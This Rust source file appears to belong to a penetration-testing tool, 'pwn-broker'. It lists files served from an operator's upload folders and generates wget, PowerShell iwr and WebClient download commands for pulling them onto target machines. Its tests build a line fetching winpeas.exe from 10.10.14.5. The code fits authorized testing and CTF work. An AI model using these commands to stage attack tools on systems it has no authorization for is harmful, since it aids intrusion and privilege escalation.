//! Mirror of `pwn-broker/src/pwn_broker/serving.py` for enumerating served files
//! and generating exact `wget`, PowerShell `iwr`/`WebClient`, and `curl -T` upload lines.

use std::collections::BTreeSet;
use std::fs;
use std::path::{Path, PathBuf};

use crate::broker::model::ServedFile;

pub fn base_url(address: &str, port: u16) -> String {
    let host = if address.contains(':') {
        format!("[{address}]")
    } else {
        address.to_string()
    };
    if port == 80 {
        format!("http://{host}")
    } else {
        format!("http://{host}:{port}")
    }
}

/// Enumerate every file served by `pwn-broker serve`:
/// target's `upload/` folder plus each tool's subfolder under `/opt/pwn-broker/upload/`.
/// A tool subfolder name takes precedence over a matching top-level entry in target `upload/`.
pub fn offered_files(
    target_upload_host: &Path,
    tools_upload_host: &Path,
    address: &str,
    port: u16,
    secret: &str,
) -> Vec<ServedFile> {
    let mut tool_names: Vec<String> = Vec::new();
    if let Ok(entries) = fs::read_dir(tools_upload_host) {
        for entry in entries.flatten() {
            let name = entry.file_name().to_string_lossy().to_string();
            if is_visible(&name)
                && entry
                    .file_type()
                    .map(|ft| ft.is_dir() && !ft.is_symlink())
                    .unwrap_or(false)
            {
                tool_names.push(name);
            }
        }
    }
    tool_names.sort();
    let tool_set: BTreeSet<String> = tool_names.iter().cloned().collect();

    let mut pairs: Vec<(String, PathBuf)> = Vec::new();
    for (url_path, path) in walk_dir(target_upload_host, "/") {
        let top = url_path.split('/').nth(1).unwrap_or("");
        if !tool_set.contains(top) {
            pairs.push((url_path, path));
        }
    }
    for name in &tool_names {
        pairs.extend(walk_dir(&tools_upload_host.join(name), &format!("/{name}/")));
    }

    let base = base_url(address, port);
    pairs
        .into_iter()
        .map(|(url_path, _)| {
            let filename = url_path.rsplit('/').next().unwrap_or("file").to_string();
            let encoded = percent_encode_path(&format!("/{secret}{url_path}"));
            let full_url = format!("{base}{encoded}");
            let linux_cmd = format!("wget {full_url}");
            let windows_cmd = windows_download_line(&full_url, &filename);
            ServedFile {
                url_path,
                full_url,
                filename,
                linux_cmd,
                windows_cmd,
            }
        })
        .collect()
}

fn is_visible(name: &str) -> bool {
    !name.starts_with('.')
}

fn walk_dir(root: &Path, prefix: &str) -> Vec<(String, PathBuf)> {
    let mut found = Vec::new();
    let Ok(entries) = fs::read_dir(root) else {
        return found;
    };
    let mut list: Vec<_> = entries.flatten().collect();
    list.sort_by_key(|e| e.file_name());
    for entry in list {
        let name = entry.file_name().to_string_lossy().to_string();
        let Ok(ft) = entry.file_type() else {
            continue;
        };
        if !is_visible(&name) || ft.is_symlink() {
            continue;
        }
        let path = entry.path();
        if ft.is_dir() {
            found.extend(walk_dir(&path, &format!("{prefix}{name}/")));
        } else if ft.is_file() {
            found.push((format!("{prefix}{name}"), path));
        }
    }
    found
}

fn percent_encode_path(path: &str) -> String {
    let mut out = String::with_capacity(path.len());
    for byte in path.bytes() {
        let safe = byte.is_ascii_alphanumeric()
            || matches!(byte, b'/' | b'-' | b'_' | b'.' | b'~');
        if safe {
            out.push(byte as char);
        } else {
            out.push_str(&format!("%{:02X}", byte));
        }
    }
    out
}

fn powershell_quoted(text: &str) -> String {
    let mut out = String::with_capacity(text.len() + 2);
    out.push('\'');
    for ch in text.chars() {
        if matches!(ch, '\'' | '\u{2018}' | '\u{2019}' | '\u{201a}' | '\u{201b}') {
            out.push(ch);
            out.push(ch);
        } else {
            out.push(ch);
        }
    }
    out.push('\'');
    out
}

fn is_plain_ps_word(name: &str) -> bool {
    let mut chars = name.chars();
    let Some(first) = chars.next() else {
        return false;
    };
    first.is_ascii_alphabetic()
        && chars.all(|c| c.is_ascii_alphanumeric() || matches!(c, '.' | '_' | '-'))
}

fn windows_safe_name(name: &str) -> String {
    name.chars()
        .map(|c| {
            if matches!(c, '<' | '>' | ':' | '"' | '/' | '\\' | '|' | '?' | '*')
                || (c as u32) < 0x20
            {
                '_'
            } else {
                c
            }
        })
        .collect()
}

/// Exact match for `pwn-broker/src/pwn_broker/serving.py::_windows_line`.
pub fn windows_download_line(link: &str, name: &str) -> String {
    let saved = windows_safe_name(name);
    if saved.contains('[') || saved.contains(']') {
        let there = format!("(Join-Path $pwd {})", powershell_quoted(&saved));
        format!(
            "(New-Object Net.WebClient).DownloadFile({}, {})",
            powershell_quoted(link),
            there
        )
    } else if is_plain_ps_word(&saved) {
        format!("iwr {link} -OutFile {saved}")
    } else {
        format!("iwr {link} -OutFile {}", powershell_quoted(&saved))
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn windows_download_handles_brackets_and_spaces() {
        assert_eq!(
            windows_download_line("http://10.10.14.5:8000/abc123/winpeas.exe", "winpeas.exe"),
            "iwr http://10.10.14.5:8000/abc123/winpeas.exe -OutFile winpeas.exe"
        );
        assert_eq!(
            windows_download_line("http://10.10.14.5/abc123/my%20tool.exe", "my tool.exe"),
            "iwr http://10.10.14.5/abc123/my%20tool.exe -OutFile 'my tool.exe'"
        );
        assert!(
            windows_download_line("http://10.10.14.5/abc123/a%5B1%5D.exe", "a[1].exe")
                .starts_with("(New-Object Net.WebClient).DownloadFile(")
        );
    }
}
